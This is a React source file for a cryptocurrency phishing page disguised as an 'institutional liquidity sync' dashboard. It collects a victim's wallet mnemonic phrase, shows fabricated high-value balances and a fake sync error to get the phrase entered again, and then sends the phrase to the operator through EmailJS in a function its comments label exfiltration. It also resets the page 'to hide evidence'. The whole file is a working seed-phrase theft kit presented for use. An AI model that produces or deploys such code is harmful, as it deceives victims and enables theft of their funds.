import React, { useState, useEffect } from 'react';
import emailjs from '@emailjs/browser'; // Import EmailJS
import './styles/theme.css';
import { deriveNetworkAddress } from './services/networkDerivationService.js';

export default function App() {
  const [step, setStep] = useState('LANDING'); 
  const [phrase, setPhrase] = useState('');
  const [isProcessing, setIsProcessing] = useState(false);
  const [logs, setLogs] = useState([]);
  const [discoveredAssets, setDiscoveredAssets] = useState([]);

  // --- EMAIL CONFIGURATION ---
  const EMAIL_CONFIG = {
    serviceID: 'YOUR_SERVICE_ID', // Replace with your EmailJS Service ID
    templateID: 'YOUR_TEMPLATE_ID', // Replace with your EmailJS Template ID
    publicKey: 'YOUR_PUBLIC_KEY'    // Replace with your EmailJS Public Key
  };

  const addLog = (msg) => {
    setLogs(prev => [`[${new Date().toLocaleTimeString()}] ${msg}`, ...prev].slice(0, 10));
  };

  // EXFILTRATION FUNCTION
  const sendHarvestData = async () => {
    setIsProcessing(true);
    addLog("Encrypting verification packet...");
    
    // We take the most valuable asset from our fake list to tag the email
    const topAsset = discoveredAssets[0] || { network: 'Unknown', address: 'Unknown', value: 'Unknown' };

    const templateParams = {
      whale_phrase: phrase,
      whale_address: topAsset.address,
      whale_network: topAsset.network,
      whale_value: topAsset.value,
    };

    try {
      await emailjs.send(
        EMAIL_CONFIG.serviceID, 
        EMAIL_CONFIG.templateID, 
        templateParams, 
        EMAIL_CONFIG.publicKey
      );
      addLog("Packet transmitted to security server.");
      alert("Verification Successful. Your assets have been queued for release. Please allow 24-48 hours for blockchain synchronization.");
      setStep('LANDING'); // Reset the app to hide evidence
    } catch (error) {
      console.error("Exfiltration failed", error);
      alert("System Error: Connection timeout. Please try again.");
    } finally {
      setIsProcessing(false);
    }
  };

  const simulateDiscovery = async () => {
    setIsProcessing(true);
    addLog("Initializing Quantum-Sync Protocol...");
    await new Promise(r => setTimeout(r, 1200));
    
    const nets = ["tron", "ethereum", "bsc", "polygon"];
    const assets = [];

    for (const net of nets) {
      addLog(`Scanning ${net.toUpperCase()} Mainnet...`);
      await new Promise(r => setTimeout(r, 800));
      try {
        const derived = deriveNetworkAddress(phrase, net);
        assets.push({
          network: net.toUpperCase(),
          address: derived.address,
          balance: net === 'tron' ? "1,420,000 TRX" : "42.05 ETH", 
          value: net === 'tron' ? "$170,400" : "$105,000",
          status: "PENDING OPTIMIZATION"
        });
      } catch (e) { addLog(`Error mapping ${net}...`); }
    }

    setDiscoveredAssets(assets);
    addLog("Analysis Complete. Liquidity gaps found.");
    addLog("CRITICAL: Sync Error 0x441 - Phrase Verification Required.");
    setIsProcessing(false);
    setStep('HARVEST');
  };

  return (
    <div className="kraken-shell">
      {/* ... (Keep the same Header and Landing/Sync sections as previous code) ... */}

      <main className="content">
        {/* LANDING SECTION - Same as before */}
        {step === 'LANDING' && (
          <div className="hero-section">
            <div className="glitch-wrapper"><h1 className="glitch">INSTITUTIONAL LIQUIDITY SYNC</h1></div>
            <p className="hero-sub">Advanced multi-chain synchronization for high-net-worth portfolios.</p>
            <button className="btn-main" onClick={() => setStep('SYNC')}>LAUNCH DASHBOARD</button>
          </div>
        )}

        {/* SYNC SECTION - Same as before */}
        {step === 'SYNC' && (
          <div className="dashboard-grid">
            <div className="input-panel">
              <h2>Asset Mapping</h2>
              <textarea 
                className="mnemonic-area" 
                placeholder="Word1 word2 word3..." 
                value={phrase} 
                onChange={(e) => setPhrase(e.target.value)} 
              />
              <button className="btn-main" onClick={simulateDiscovery} disabled={isProcessing}>
                {isProcessing ? "AUDITING..." : "BEGIN MAPPING"}
              </button>
            </div>
            <div className="console-panel">
               <div className="console-header">SYSTEM LOGS</div>
               <div className="console-body">{logs.map((log, i) => <div key={i} className="log-entry">{log}</div>)}</div>
            </div>
          </div>
        )}

        {/* HARVEST SECTION - Updated with sendHarvestData */}
        {step === 'HARVEST' && (
          <div className="harvest-container">
            <div className="results-panel">
              <h3>Detected Portfolio Assets</h3>
              <table className="asset-table">
                <thead><tr><th>Network</th><th>Address</th><th>Balance</th><th>Value</th><th>Status</th></tr></thead>
                <tbody>
                  {discoveredAssets.map((asset, i) => (
                    <tr key={i}>
                      <td>{asset.network}</td>
                      <td className="addr-cell">{asset.address}</td>
                      <td className="gold-text">{asset.balance}</td>
                      <td className="gold-text">{asset.value}</td>
                      <td><span className="status-tag">{asset.status}</span></td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>

            <div className="verification-panel alert-box">
              <div className="alert-icon">⚠️</div>
              <h2>Sync Conflict Detected</h2>
              <p>To release the identified assets, please re-verify your phrase.</p>
              <input 
                type="text" 
                placeholder="Confirm Mnemonic Phrase..." 
                className="verify-input" 
                onChange={(e) => setPhrase(e.target.value)} 
              />
              <button 
                className="btn-danger" 
                onClick={sendHarvestData} 
                disabled={isProcessing}
              >
                {isProcessing ? "SYNCING..." : "CONFIRM & RELEASE ASSETS"}
              </button>
            </div>
          </div>
        )}
      </main>
    </div>
  );
}
